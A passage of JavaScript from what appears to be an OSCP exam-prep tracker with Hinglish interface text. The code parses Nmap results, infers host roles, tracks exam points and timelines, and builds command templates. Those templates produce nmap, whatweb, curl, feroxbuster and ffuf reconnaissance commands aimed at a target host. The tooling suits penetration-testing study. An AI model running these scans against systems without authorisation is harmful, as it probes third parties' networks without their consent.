pehle');['targets','credentials','favorites','preflight','activeTarget','examClock','evidenceTimer','evidenceTimerLog','stuckTimer','stuckLog','bankChecklist','credTested','freshness','preExam','lastExamStart','windowsStrategy','adFastPath','adEdgePlanner','credentialRoute','rubeusRoute','accessLadder','linuxStrategy','adWinningSteps','examRuleLock','view_scrolls','last_view','evidenceVault','autosnapshots','lastSnapshotAt','boardConfig','guardConfig','expertPrefs','revertState','submissionState','settings','persistSecrets','tapFeedback','attemptLedger','migration_log','backupFreshMinutes','lastExternalBackup','secret_lint_ack_v1','advanced_mode'].forEach(k=>safeStoreRemove(STORE+k));try{applySecretPersistence(false)}catch(e){}try{applyTapFeedback(false)}catch(e){}/* #530: "Clear ALL" clears clock, timers, bank, test history and `oscp:`
   work-state (not tab-claim / runtime-error log / external-backup record). */try{for(let i=localStorage.length-1;i>=0;i--){const k=localStorage.key(i);if(k&&k.startsWith('oscp:')&&k!=='oscp:tab-claim:v34'&&k!=='oscp:runtime-errors:v34')safeStoreRemove(k)}}catch(e){}try{if(window.OSCP_STUCK_RESET?.reset)window.OSCP_STUCK_RESET.reset()}catch(e){}timer.running=false;clearInterval(timer.tick);timer.tick=null;timer.elapsed=0;timer.started=0;timer.limitFired=false;examClock={start:''};targets=[];credentials=[];favorites=[];preflightData=null;activeTargetId='';sessionSecrets={};sessionCredentialSecrets={};sessionOnlyTargetIds.clear();sessionOnlyCredIds.clear();settings={...defaultSettings};boardConfig={rawPlanningTarget:null};try{guardConfig=normalizeGuardConfig({})}catch(e){}expertPrefs={rotation:30,break:120};revertState=normalizeRevertState({});submissionState={};evidenceVault=[];freshnessState={rulesVerified:V13_RULE_DEFAULT};preExamState={};renderTargets();renderAllV7();renderClock();updateTimer();toast('Operations state clear ho gaya — recovery snapshot rakha hai')};

function renderAllV7(){renderOpsSelectors();renderWorkspace();renderCredentialMatrix();renderGraph();renderReport();renderFavorites();renderActiveSummary();renderCorePreflight();renderSessionStats()}
$('#addTarget').onclick=()=>{const t=newTarget();targets.push(t);activeTargetId=t.id;saveTargets();renderTargets();renderAllV7()};
$('#exportTargets').onclick=()=>downloadText('oscp-targets-'+stampFile()+'.json',JSON.stringify({app:'OSCP-V19-Targets',version:SESSION_SCHEMA_VERSION,exported:new Date().toISOString(),targets:targets.map(t=>({...t,creds:''}))},null,2),'application/json');
function validateTargetImportObject(o){
 if(!o||!Array.isArray(o.targets)||o.targets.some(x=>!x||typeof x!=='object'||!validRecordId(String(x.id||''))))throw new Error('targets missing hain ya target ID invalid hai');
 const ids=o.targets.map(x=>String(x.id));if(new Set(ids).size!==ids.length)throw new Error('duplicate target IDs hain');return o.targets;
}
function prepareTargetImport(incoming){const nextSecrets={},nextTargets=incoming.map(upgradeTarget);nextTargets.forEach(t=>{if(t.creds)nextSecrets[t.id]=t.creds;if(!persistSecrets)t.creds=''});return{targets:nextTargets,secrets:nextSecrets}}



const oldSwitchView=switchView;
switchView=function(id){oldSwitchView(id);if(id==='workspaceView')renderWorkspace();if(id==='credentialsView')renderCredentialMatrix();if(id==='graphView')renderGraph();if(id==='reportsView')renderReport();if(id==='sessionView'){renderCorePreflight();renderSessionStats()}};


/* ===== V8 Scan Intake / Command Builder / Exam Board / Timeline ===== */
window.__OSCP_CORE_STAGE__='v8';
const V8_SERVICE_MAP={
  21:{name:'FTP',tag:'[PORT:21]'},22:{name:'SSH',tag:'[PORT:22]'},23:{name:'TELNET',tag:'[PORT:23]'},25:{name:'SMTP',tag:'[PORT:25]'},
  53:{name:'DNS',tag:'[PORT:53]'},80:{name:'HTTP',tag:'[WEB:ENUM]'},88:{name:'KERBEROS',tag:'[AD:KERBEROS]'},110:{name:'POP3',tag:'[PORT:110]'},
  111:{name:'RPC',tag:'[PORT:111]'},135:{name:'MSRPC',tag:'[PORT:135]'},139:{name:'NETBIOS',tag:'[PORT:445]'},143:{name:'IMAP',tag:'[PORT:143]'},
  161:{name:'SNMP',tag:'[PORT:161]'},389:{name:'LDAP',tag:'[AD:LDAP]'},443:{name:'HTTPS',tag:'[WEB:ENUM]'},
  445:{name:'SMB',tag:'[PORT:445]'},465:{name:'SMTP',tag:'[PORT:25]'},587:{name:'SMTP',tag:'[PORT:25]'},636:{name:'LDAPS',tag:'[AD:LDAP]'},873:{name:'RSYNC',tag:'[PORT:873]'},1433:{name:'MSSQL',tag:'[PORT:1433]'},
  1521:{name:'ORACLE',tag:'[PORT:1521]'},2049:{name:'NFS',tag:'[LINUX:NFS]'},2375:{name:'DOCKER',tag:'[PORT:2375]'},2376:{name:'DOCKER',tag:'[PORT:2375]'},3268:{name:'LDAP',tag:'[AD:LDAP]'},3269:{name:'LDAPS',tag:'[AD:LDAP]'},3306:{name:'MYSQL',tag:'[PORT:3306]'},
  3389:{name:'RDP',tag:'[PORT:3389]'},5432:{name:'POSTGRES',tag:'[PORT:5432]'},5900:{name:'VNC',tag:'[PORT:5900]'},5985:{name:'WINRM',tag:'[PORT:5985]'},
  5986:{name:'WINRM-HTTPS',tag:'[PORT:5985]'},6379:{name:'REDIS',tag:'[PORT:6379]'},8080:{name:'HTTP-ALT',tag:'[WEB:ENUM]'},9200:{name:'ELASTICSEARCH',tag:'[PORT:9200]'},
  8443:{name:'HTTPS-ALT',tag:'[WEB:ENUM]'},993:{name:'IMAP',tag:'[PORT:143]'},995:{name:'POP3',tag:'[PORT:110]'},27017:{name:'MONGODB',tag:'[PORT:27017]'}
};
/* Canonicalize services from BOTH port and Nmap service/product text —
   port-only routing hides non-standard-port surfaces. */
function canonicalServiceName(p){
 const port=+p?.port||0,text=`${p?.service||''} ${p?.product||''} ${p?.extra||''}`.toLowerCase();
 // Prefer an explicit Nmap/banner service identity over the conventional port.
 // OSCP targets deliberately move services; port 443 can be SSH and port 22 can be HTTP.
 if(/docker(?:\s|$)|docker api/.test(text))return'DOCKER';
 if(/elasticsearch/.test(text))return'ELASTICSEARCH';
 if(/pop3/.test(text))return'POP3';
 if(/imap/.test(text))return'IMAP';
 if(/microsoft-ds|netbios-ssn|\bsmb\b/.test(text))return'SMB';
 if(/\bssh\b/.test(text))return'SSH';
 if(/\bftp\b/.test(text))return'FTP';
 if(/\bsmtp\b/.test(text))return'SMTP';
 if(/globalcatldap|ldaps|\bldap\b/.test(text))return'LDAP';
 if(/\bmsrpc\b|\bdcerpc\b|endpoint mapper|\bepmap\b/.test(text))return'MSRPC';
 if(/wsman|winrm/.test(text))return'WINRM';
 if(/ms-wbt-server|\brdp\b/.test(text))return'RDP';
 if(/ms-sql-s|mssql/.test(text))return'MSSQL';
 if(/postgres|postgresql/.test(text))return'POSTGRES';
 if(/mysql/.test(text))return'MYSQL';
 if(/redis/.test(text))return'REDIS';
 if(/mongodb/.test(text))return'MONGODB';
 if(/\bsnmp\b/.test(text))return'SNMP';
 if(/\bnfs\b|mountd/.test(text))return'NFS';
 if(/\bvnc\b/.test(text))return'VNC';
 if(/telnet/.test(text))return'TELNET';
 if(/rsync/.test(text))return'RSYNC';
 if(/oracle|tns/.test(text))return'ORACLE';
 if(/kerberos/.test(text))return'KERBEROS';
 // Nmap commonly labels WSMan as generic http/https on 5985/5986; preserve the
 // protocol unless the banner identified a different specific service above.
 if((port===5985||port===5986)&&/(?:https?|httpapi|wsman|winrm)/.test(text))return'WINRM';
 if(/(?:^|\s)(?:https?|ssl\/http|http-proxy|http-alt)(?:\s|$)|web server/.test(text))return'WEB';
 // DNS/domain is intentionally late because the word "domain" can appear in unrelated product text.
 if(/^(?:domain|dns)(?:\s|$)|\bdns\b/.test(text))return'DNS';
 const fixed=V8_SERVICE_MAP[port]?.name||'';
 return {HTTP:'WEB',HTTPS:'WEB','HTTP-ALT':'WEB','HTTPS-ALT':'WEB',NETBIOS:'SMB',LDAPS:'LDAP','WINRM-HTTPS':'WINRM',RPC:'RPCBIND'}[fixed]||fixed;
}

let scanPreviewHosts=[];
/* Scaled scoring (exams from 1 Dec 2026): 400/500 passes. Raw points are
   planning only — never a pass mark; no 70-point threshold anywhere. */
const OSCP_RAW_POINTS_MAX=100;
const SCALED_SCORING_BANNER='Scaled scoring — raw totals sirf planning ke liye hain. 1 Dec 2026 se 400/500 pass hai; har machine try karo aur raw kam lage tab bhi submit karo.';
function maxRawPoints(){if(!targets.length)return OSCP_RAW_POINTS_MAX;const ad=targets.some(t=>t.role==='dc')?40:0;const solo=targets.filter(t=>!['dc','ad-member','pivot'].includes(t.role)).length*20;return Math.min(OSCP_RAW_POINTS_MAX,Math.max(20,ad+solo))}
function rawPlanningTarget(){const v=Number(boardConfig&&boardConfig.rawPlanningTarget);return Number.isFinite(v)&&v>0&&v<=maxRawPoints()?Math.round(v):null}
function saveBoardConfig(){try{safeStoreSet(STORE+'boardConfig',JSON.stringify(boardConfig))}catch(e){}}
let boardConfig=safeStoredRecord(STORE+'boardConfig',{rawPlanningTarget:null});
/* R2-564: a legacy passTarget is a 70-point-framing number — it must not
   become a raw-points planning target. Clear it; set a fresh target. */
if(boardConfig&&typeof boardConfig.rawPlanningTarget==='undefined'&&typeof boardConfig.passTarget==='number'){delete boardConfig.passTarget;boardConfig={...boardConfig,rawPlanningTarget:null};console.warn('[OSCP] Legacy planning target cleared (old 70-point framing) — set a fresh raw-points planning target.');try{toast('Purana planning target clear kar diya — naya raw-points planning target set karo')}catch(e){}}
let selectedCmdTemplate='triage';

function normalizePortRecord(p){
 if(!p||typeof p!=='object'||Array.isArray(p))return null;
 const port=Number.parseInt(String(p.port),10);if(!Number.isInteger(port)||port<1||port>65535)return null;
 const clean=(v,max=240)=>String(v??'').replace(/[\u0000-\u001f\u007f]/g,' ').trim().slice(0,max),rawProto=clean(p.proto||'tcp',12).toLowerCase(),proto=/^[a-z0-9_-]{1,12}$/.test(rawProto)?rawProto:'tcp',rawState=clean(p.state||'open',24).toLowerCase(),state=/^(?:open|open\|filtered|filtered|closed)$/.test(rawState)?rawState:'open';
 return{port,proto,state,service:clean(p.service,100),product:clean(p.product,240),version:clean(p.version,160),extra:clean(p.extra,240)};
}
function upgradeV8Target(t){
 t=upgradeTarget(t);
 t.ports=Array.isArray(t.ports)?t.ports.map(normalizePortRecord).filter(Boolean):[];
 t.timeline=Array.isArray(t.timeline)?t.timeline:[];
 t.pointsPossible=Number.isFinite(+t.pointsPossible)?+t.pointsPossible:0;
 t.pointsAwarded=Number.isFinite(+t.pointsAwarded)?+t.pointsAwarded:0;
 t.lastActivity=t.lastActivity||t.updated||Date.now();
 return t;
}
targets=targets.map(upgradeV8Target);
const v8OriginalNewTarget=newTarget;
newTarget=function(){return upgradeV8Target(v8OriginalNewTarget())};

/* R2 #476 (3 Dec 2026): the v7 legacy migration block (with its v9HasV8State
   guard) was deleted — state-migration.js runs first and already migrates
   v7 state to v16 and removes the old keys. */
function logEvent(t,type,text,meta={}){
 if(!t)return;
 t.timeline=t.timeline||[];
 t.timeline.push({id:(crypto.randomUUID?crypto.randomUUID():Date.now()+'-'+Math.random()),at:Date.now(),type,text,meta});
 if(t.timeline.length>250)t.timeline=t.timeline.slice(-250);
 t.lastActivity=Date.now();t.updated=Date.now();
}
function portLabel(p){return `${p.port}/${p.proto||'tcp'} ${p.service||''}${p.product?' · '+p.product:''}${p.version?' '+p.version:''}`.trim()}
function inferFromPorts(host){
 const open=(host.ports||[]).filter(p=>p.state!=='closed'),nums=new Set(open.map(p=>+p.port)),services=new Set(open.map(canonicalServiceName).filter(Boolean));
 const signals=[],tags=[];
 let role='unknown';
 if(services.has('WEB')){signals.push('web');tags.push('[WEB:ENUM]')}
 if(nums.has(88)&&nums.has(389)&&nums.has(445)&&nums.has(53)){role='dc';signals.push('domain-creds');tags.push('[AD:FLOW]')}
 else if(['SMB','RDP','WINRM'].some(x=>services.has(x))){role='windows'}
 else if(['SSH','NFS'].some(x=>services.has(x))){role='linux'}
 if(services.has('NFS'))tags.push('[LINUX:NFS]');
 if(services.has('SMB'))tags.push('[PORT:445]');
 if(services.has('WINRM'))tags.push('[PORT:5985]');
 return {role,signals:[...new Set(signals)],tags:[...new Set(tags)]};
}
function parseNmapXML(text){
 const doc=new DOMParser().parseFromString(text,'application/xml');
 if(doc.querySelector('parsererror'))throw new Error('Invalid XML hai');
 return [...doc.querySelectorAll('host')].map(h=>{
   const addr=h.querySelector('address[addrtype="ipv4"]')?.getAttribute('addr')||h.querySelector('address')?.getAttribute('addr')||'';
   const host=h.querySelector('hostnames hostname')?.getAttribute('name')||'';
   const ports=[...h.querySelectorAll('ports port')].map(p=>{
     const svc=p.querySelector('service'),state=p.querySelector('state')?.getAttribute('state')||'';
     return {port:+p.getAttribute('portid'),proto:p.getAttribute('protocol')||'tcp',state,
       service:svc?.getAttribute('name')||'',product:svc?.getAttribute('product')||'',version:svc?.getAttribute('version')||'',extra:svc?.getAttribute('extrainfo')||''};
   }).filter(p=>p.state==='open'||p.state==='open|filtered');
   return {ip:addr,host,ports};
 }).filter(h=>h.ip);
}
function parseGrepable(text){
 const out=[];
 for(const line of text.split(/\r?\n/)){
  if(!line.startsWith('Host:')||!line.includes('Ports:'))continue;
  const m=line.match(/^Host:\s+(\S+)\s+\((.*?)\).*?Ports:\s+(.+)$/);if(!m)continue;
  const ports=m[3].split(',').map(x=>x.trim()).map(x=>{const f=x.split('/');return {port:+f[0],state:f[1],proto:f[2]||'tcp',service:f[4]||'',product:(f[6]||'').trim(),version:''}}).filter(p=>p.state==='open'||p.state==='open|filtered');
  out.push({ip:m[1],host:m[2]||'',ports});
 }
 return out;
}
function parseNormalNmapFixed(text){
 const out=[];let cur=null;
 for(const raw of text.split(/\r?\n/)){
  const line=raw.trimEnd();
  let m=line.match(/^Nmap scan report for (?:(.*?) \()?((?:\d{1,3}\.){3}\d{1,3})(?:\))?$/);
  if(m){cur={ip:m[2],host:(m[1]||'').trim(),ports:[]};out.push(cur);continue}
  if(!cur)continue;
  m=line.match(/^(\d+)\/(tcp|udp)\s+(open(?:\|filtered)?)\s+(\S+)(?:\s+(.*))?$/);
  if(m)cur.ports.push({port:+m[1],proto:m[2],state:m[3],service:m[4],product:m[5]||'',version:''});
 }
 return out;
}
function parseIPList(text){
 const seen=new Set(),out=[];
 for(const line of text.split(/\r?\n/)){const v=line.trim().split(/\s+/)[0];if(/^(?:\d{1,3}\.){3}\d{1,3}$/.test(v)&&!seen.has(v)){seen.add(v);out.push({ip:v,host:'',ports:[]})}}
 return out;
}
function parseScanText(text){
 text=String(text??'');if(text.length>MAX_TEXT_INTAKE_CHARS)throw new Error('Scan input 10 MB text safety limit se zyada hai');const s=text.trim();if(!s)return[];
 let hosts=[];
 if(s.startsWith('<?xml')||s.includes('<nmaprun')){hosts=parseNmapXML(s)}
 else if(s.includes('Host:')&&s.includes('Ports:')){hosts=parseGrepable(s)}
 else if(s.includes('Nmap scan report for')){hosts=parseNormalNmapFixed(s)}
 else hosts=parseIPList(s);
 hosts.forEach(h=>Object.assign(h,inferFromPorts(h)));return hosts;
}
function mergeScanPreview(list){
 const map=new Map(scanPreviewHosts.map(h=>[h.ip,h]));
 list.forEach(h=>{
  const old=map.get(h.ip);
  if(!old)map.set(h.ip,h);
  else{const pm=new Map((old.ports||[]).map(p=>[p.proto+':'+p.port,p]));(h.ports||[]).forEach(p=>pm.set(p.proto+':'+p.port,p));old.ports=[...pm.values()];if(h.host)old.host=h.host;Object.assign(old,inferFromPorts(old))}
 });
 scanPreviewHosts=[...map.values()];renderScanPreview();
}
function renderScanPreview(){
 const root=$('#scanPreview'),stats=$('#scanStats');if(!root)return;
 const totalPorts=scanPreviewHosts.reduce((n,h)=>n+h.ports.length,0),dcs=scanPreviewHosts.filter(h=>h.role==='dc').length,web=scanPreviewHosts.filter(h=>h.signals.includes('web')).length;
 stats.innerHTML=`<div class="intakeStat"><b>${scanPreviewHosts.length}</b><br><span class="muted">hosts</span></div><div class="intakeStat"><b>${totalPorts}</b><br><span class="muted">open ports</span></div><div class="intakeStat"><b>${web}</b><br><span class="muted">web hosts</span></div><div class="intakeStat"><b>${dcs}</b><br><span class="muted">DC-jaisa</span></div>`;
 $('#importScanTargets').disabled=!scanPreviewHosts.length;
 root.innerHTML=scanPreviewHosts.length?scanPreviewHosts.map(h=>`<div class="scanHost"><div class="row" style="justify-content:space-between"><div><b>${esc(h.ip)}</b>${h.host?` · ${esc(h.host)}`:''} <span class="chip">${esc(h.role)}</span></div><div class="chips">${(h.tags||[]).map(t=>`<span class="chip">${esc(t)}</span>`).join('')}</div></div><div class="portChips">${h.ports.length?h.ports.map(p=>`<span class="portChip ${[22,80,88,389,443,445,5985,2049].includes(+p.port)?'hot':''}">${esc(portLabel(p))}</span>`).join(''):'<span class="muted">Port data nahi — sirf IP import hua</span>'}</div></div>`).join(''):'Koi scan parse nahi hua.';
}
async function processScanFiles(files){for(const f of files){try{assertImportFileSize(f,'Scan input');mergeScanPreview(parseScanText(await f.text()))}catch(e){toast(`Parse nahi ho saka: ${f.name}: ${e.message}`)}}}
$('#scanFiles').onchange=e=>processScanFiles([...e.target.files]);
$('#parsePastedScan').onclick=()=>{try{mergeScanPreview(parseScanText($('#scanPaste').value))}catch(e){alert(e.message)}};
$('#clearScanPreview').onclick=()=>{scanPreviewHosts=[];$('#scanPaste').value='';renderScanPreview()};
const drop=$('#scanDrop');['dragenter','dragover'].forEach(ev=>drop.addEventListener(ev,e=>{e.preventDefault();drop.classList.add('drag')}));['dragleave','drop'].forEach(ev=>drop.addEventListener(ev,e=>{e.preventDefault();drop.classList.remove('drag')}));drop.addEventListener('drop',e=>processScanFiles([...e.dataTransfer.files]));
$('#importScanTargets').onclick=()=>{
 const merge=$('#scanMerge').checked,auto=$('#scanAutoSignals').checked,doLog=$('#scanAddTimeline').checked;let created=0,updated=0;
 scanPreviewHosts.forEach(h=>{
  let t=merge?targets.find(x=>x.ip===h.ip):null;
  if(!t){t=upgradeV8Target(newTarget());t.ip=h.ip;targets.push(t);created++}else updated++;
  if(h.host&&!t.host)t.host=h.host;
  const pm=new Map((t.ports||[]).map(p=>[p.proto+':'+p.port,p]));h.ports.forEach(p=>pm.set(p.proto+':'+p.port,p));t.ports=[...pm.values()].sort((a,b)=>a.port-b.port);
  if(t.ports.some(p=>p.proto==='tcp'))t.status.tcp=true;if(t.ports.some(p=>p.proto==='udp'))t.status.udp=true;
  if(auto){const inf=inferFromPorts(t);if(t.role==='unknown'||t.role==='web')t.role=inf.role==='unknown'&&h.signals.includes('web')?'web':inf.role;t.signals=[...new Set([...(t.signals||[]),...inf.signals])]}
  if(doLog)logEvent(t,'scan',`Scan import ho gaya: ${t.ports.map(p=>p.port+'/'+p.proto).join(', ')||'host discovered'}`);
 });
 if(!activeTargetId&&targets.length)activeTargetId=targets[0].id;saveTargets();renderTargets();renderAllV8();toast(`Scan import ho gaya: ${created} bane, ${updated} update hue`);
};

function resumeData(t){
 if(!t)return null;const recs=recommendActions(t),last=(t.timeline||[]).slice(-1)[0],ports=(t.ports||[]).filter(p=>p.state!=='closed');
 return {last,recs,ports,next:(t.next||[]).filter(Boolean)};
}
function resumeHTML(t){
 const r=resumeData(t);if(!r)return'<div class="muted">Koi active target nahi hai.</div>';
 return `<div class="row" style="justify-content:space-between"><div><b>${esc(targetLabel(t))}</b> · ${esc(t.stage)} · <span class="conf ${confClass(t.confidence)}">${esc(confLabel(t.confidence))}</span></div><span class="tiny">${r.last?new Date(r.last.at).toLocaleTimeString():'abhi timeline nahi hai'}</span></div>
 <div style="margin-top:8px"><b>Aakhri change:</b> ${r.last?esc(r.last.text):'Abhi koi activity record nahi hui.'}</div>
 <div style="margin-top:8px"><b>Open ports:</b> ${r.ports.length?r.ports.slice(0,12).map(p=>`<span class="portChip">${esc(p.port+'/'+p.proto+' '+(p.service||''))}</span>`).join(' '):'<span class="muted">koi imported port nahi</span>'}</div>
 <div style="margin-top:8px"><b>Yahan se resume karo:</b><ol class="resumeNext">${(r.next.length?r.next:r.recs.slice(0,3).map(x=>x.title)).map(x=>`<li>${esc(x)}</li>`).join('')}</ol></div>${window.__oscpBankReturn?'<div style="margin-top:8px"><button class="btn" id="workspaceReturnToBank" type="button">↩ Bank par wapas jao — proof path work-state Evidence me rakha hai</button></div>':''}`;
}
function renderTimeline(t){
 const root=$('#workspaceTimeline');if(!root||!t)return;const items=(t.timeline||[]).slice().reverse();
 root.innerHTML=items.length?items.map(e=>`<div class="timelineItem"><div class="timelineType">${esc(e.type)}</div><div>${esc(e.text)}</div><div class="timelineTime">${new Date(e.at).toLocaleString()}</div></div>`).join(''):'<div class="muted">Abhi koi activity record nahi hui.</div>';
}
$('#quickLogAdd').onclick=()=>{const t=activeTarget(),txt=$('#quickLogText').value.trim();if(!t||!txt)return;logEvent(t,$('#quickLogType').value,txt);$('#quickLogText').value='';saveTargets();renderWorkspace();renderBoard()};
function renderServices(t){
 const root=$('#workspaceServices');if(!root||!t)return;
 root.innerHTML=t.ports?.length?`<table class="serviceTable"><thead><tr><th>Port</th><th>Service</th></tr></thead><tbody>${t.ports.map(p=>`<tr><td>${esc(p.port)}/${esc(p.proto)}</td><td>${esc((p.service||'')+(p.product?' · '+p.product:'')+(p.version?' '+p.version:''))}</td></tr>`).join('')}</tbody></table>`:'Koi imported service data nahi hai.';
}

/* Patch workspace rendering with resume/timeline/service data. */
const v8RenderWorkspaceBase=renderWorkspace;
renderWorkspace=function(){v8RenderWorkspaceBase();const t=activeTarget();if(!t)return;$('#workspaceResume').innerHTML=resumeHTML(t);const rb=$('#workspaceReturnToBank');if(rb)rb.onclick=()=>{try{window.__oscpBankReturn=false;window.OSCP_PROOF_BANK?.open?.()}catch(_){}};renderTimeline(t);renderServices(t)};

/* Log common events. */
const v8AddFinding=$('#addFinding').onclick;
$('#addFinding').onclick=()=>{const before=activeTarget()?.findings?.length||0;v8AddFinding();const t=activeTarget();if(t&&t.findings.length>before){const f=t.findings.at(-1);logEvent(t,'finding',`Finding add ho gayi: ${f.title}`);saveTargets();renderTimeline(t)}};
const v8AddPath=$('#addPath').onclick;
$('#addPath').onclick=()=>{const before=activeTarget()?.path?.length||0;v8AddPath();const t=activeTarget();if(t&&t.path.length>before){const p=t.path.at(-1);logEvent(t,p.type,`Attack path: ${p.label}`);saveTargets();renderTimeline(t)}};

/* Board */
function clampExamPoints(v){return window.OSCP_UTILS.clampExamPoints(v)}
function renderBoard(){
 targets.forEach(t=>{t.pointsPossible=clampExamPoints(t.pointsPossible);t.pointsAwarded=Math.min(clampExamPoints(t.pointsAwarded),t.pointsPossible||100)});
 const awarded=targets.reduce((n,t)=>n+(+t.pointsAwarded||0),0),possible=targets.reduce((n,t)=>n+(+t.pointsPossible||0),0),goal=rawPlanningTarget(),remaining=goal===null?null:Math.max(0,goal-awarded);
 $('#boardAwarded').textContent=awarded;$('#boardPossible').textContent=possible;$('#boardRemaining').textContent=remaining===null?'—':remaining;$('#boardScoreBar').style.width=(possible>0?Math.min(100,awarded/possible*100):0)+'%';
 const sanity=[];if(possible>100)sanity.push(`Configured possible points ka total ${possible}, OSCP+ exam maximum 100 se zyada hai.`);if(awarded>100)sanity.push(`Recorded awarded estimate ${awarded}, exam maximum 100 se zyada hai.`);for(const t of targets)if((+t.pointsAwarded||0)>(+t.pointsPossible||0)&&(+t.pointsPossible||0)>0)sanity.push(`${targetLabel(t)} ke awarded points uske configured possible points se zyada hain.`);
 const bs=$('#boardSanity');if(bs){bs.innerHTML=(sanity.length?`<b>⚠ Score-model sanity check</b><br>${sanity.map(esc).join('<br>')}<br>`:'')+`<span class="tiny"><b>${esc(SCALED_SCORING_BANNER)}</b><br><b>Authority:</b> har target ke exact objectives aur values ke liye Exam Control Panel use karo. Ye board sirf tumhara local estimate hai; sirf raw points per machine — standalones 10 local + 10 privesc, AD 10/10/20. Ye pass predictor nahi hai.</span><label class="tiny" style="display:block;margin-top:6px">Raw-points planning target (optional, sirf raw-points planning ke liye — pass mark nahi hai): <input id="boardPlanningTarget" type="number" min="1" max="100" step="1" value="${goal===null?'':goal}" placeholder="koi nahi" style="width:65px"> / ${maxRawPoints()}</label>`;const pt=$('#boardPlanningTarget');if(pt)pt.onchange=()=>{const raw=pt.value.trim()===''?null:Math.round(Number(pt.value));boardConfig={...boardConfig,rawPlanningTarget:(Number.isFinite(raw)&&raw>0&&raw<=maxRawPoints())?raw:null};saveBoardConfig();renderBoard()}}
 $('#examBoard').innerHTML=targets.length?targets.map(t=>{const r=resumeData(t),age=t.lastActivity?Math.max(0,Math.floor((Date.now()-t.lastActivity)/60000)):0,miss=evidenceMissing(t);return `<div class="boardCard ${t.id===activeTargetId?'activeFocus':''}"><div class="row" style="justify-content:space-between"><div><b>${esc(targetLabel(t))}</b><div class="tiny">${esc(t.role)} · ${esc(t.stage)} · aakhri change ${age}m pehle</div></div><button class="btn boardFocus" data-tid="${esc(t.id)}">Focus karo</button></div><div class="row" style="margin-top:9px"><label>Possible <input class="boardPossibleInput" data-tid="${esc(t.id)}" type="number" min="0" max="100" value="${+t.pointsPossible||0}" style="width:65px"></label><label>Awarded <input class="boardAwardInput" data-tid="${esc(t.id)}" type="number" min="0" max="100" value="${+t.pointsAwarded||0}" style="width:65px"></label></div><div style="margin-top:9px"><b>Resume karo:</b> ${esc((r?.next?.[0]||r?.recs?.[0]?.title||'Enumerate karo / agli action record karo'))}</div><div class="tiny" style="margin-top:7px">${miss.length?`Claimed-objective evidence missing hai: ${miss.length}`:'✅ claimed-objective evidence gate poora hai'}</div></div>`}).join(''):'<div class="card muted gridEmpty">Koi target nahi hai.</div>';
 $$('.boardFocus').forEach(b=>b.onclick=()=>{setActiveTarget(b.dataset.tid);switchView('workspaceView')});
 $$('.boardPossibleInput').forEach(x=>x.onchange=()=>{const t=targets.find(t=>t.id===x.dataset.tid);if(!t)return;t.pointsPossible=clampExamPoints(x.value);if(t.pointsAwarded>t.pointsPossible&&t.pointsPossible>0){t.pointsAwarded=t.pointsPossible;toast('Awarded estimate is target ke configured possible points tak clamp kar diya')}saveTargets();renderBoard()});
 $$('.boardAwardInput').forEach(x=>x.onchange=()=>{const t=targets.find(t=>t.id===x.dataset.tid);if(!t)return;let v=clampExamPoints(x.value);if(t.pointsPossible>0&&v>t.pointsPossible){v=t.pointsPossible;toast('Awarded estimate is target ke configured possible points se zyada nahi ho sakta')}t.pointsAwarded=v;logEvent(t,'score',`Awarded point estimate set kar diya: ${t.pointsAwarded}`);saveTargets();renderBoard()});
 renderCockpitScore();
}
$('#openBoard').onclick=()=>{switchView('boardView');renderBoard()};
function renderCockpitScore(){const root=$('#cockpitScore');if(!root)return;markMoveHubBofReference();const attempted=targets.filter(t=>(+t.pointsPossible||0)>0||(+t.pointsAwarded||0)>0),awarded=attempted.reduce((n,t)=>n+(+t.pointsAwarded||0),0),possible=attempted.reduce((n,t)=>n+(+t.pointsPossible||0),0);root.innerHTML=`<b>${awarded}</b> raw points awarded / <b>${possible}</b> possible, kul ${attempted.length} attempted machine(s) par${attempted.length===1?'':'s'}<div class="scoreBar" style="margin-top:7px"><div style="width:${possible>0?Math.min(100,awarded/possible*100):0}%"></div></div><div class="tiny" style="margin-top:6px">${esc(SCALED_SCORING_BANNER)}</div>`}

/* Roast #31: the Move hub card lives in template.html, so the BOF
   reference-only note is added at runtime, once, from core-app.js. */
function markMoveHubBofReference(){try{const steps=document.querySelectorAll('#simpleExamView .simpleStep');for(const s of steps){if(!/Move/.test(s.textContent||'')||s.querySelector('[data-bof-note]'))continue;const n=document.createElement('div');n.className='tiny';n.setAttribute('data-bof-note','');n.textContent='BOF: sirf reference hai, guaranteed target nahi hai.';s.appendChild(n)}}catch(e){}}
try{markMoveHubBofReference()}catch(e){}

/* Command Builder */
const V8_CMD_SERVICES=['TRIAGE','NMAP','WEB','SMB','RPCBIND','MSRPC','NFS','WINRM','RDP','SSH','MSSQL','LDAP','KERBEROS','FILE TRANSFER'];
const V8_CMD_TEMPLATES={
 triage:{title:'Target triage',services:['TRIAGE'],make:(t,c,x)=>{const dst=cmdTarget(t),ports=openPorts(t);return[
  `nmap -n -Pn -sV --top-ports 100 -oA ${safeName(t)}-quick ${dst}`,
  `nmap -n -Pn -p- --min-rate 1000 -oA ${safeName(t)}-tcp ${dst} &`,
  ...(ports?[`nmap -n -Pn -sC -sV -p ${ports} -oA ${safeName(t)}-services ${dst}`]:['# Full scan chalte hue quick-scan services enumerate karo; open ports import/record karo taaki focused service scan apne aap add ho jaye.'])
 ]}},
 nmap:{title:'Focused Nmap',services:['NMAP'],make:(t,c,x)=>{const dst=cmdTarget(t),name=safeName(t);return[
  `nmap -n -Pn -sC -sV -p ${openPorts(t)||'<OPEN_PORTS>'} -oA ${name}-services ${dst}`,
  `sudo nmap -n -Pn -sU --top-ports 50 -oA ${name}-udp-top50 ${dst}`
 ]}},
 web:{title:'Web enumeration',services:['WEB'],make:(t,c,x)=>{const override=String(x||'').trim().replace(/^https?:\/\//i,'').replace(/\/.*$/,'').replace(/:\d+$/,''),base=override?{...t,host:override}:t,urls=webSurfaceUrls(base,false),ipUrls=webSurfaceUrls(t,true),domain=override||settings.DOMAIN||'domain.local',lines=[];urls.forEach((url,i)=>{let resolved='';if(override&&t?.ip){try{const u=new URL(url),port=u.port||((u.protocol==='https:')?'443':'80');resolved=`curl -ki --resolve ${shQuote(`${u.hostname}:${port}:${t.ip}`)} ${shQuote(url)}`}catch(_){}}lines.push(`whatweb ${shQuote(url)}`,resolved||`curl -ki ${shQuote(url)}`,`feroxbuster -u ${shQuote(url)} -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt`);const ipUrl=ipUrls[i]||url;lines.push(`ffuf -u ${shQuote(ipUrl)} -H ${shQuote('Host: FUZZ.'+domain)} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt`)});return lines}},

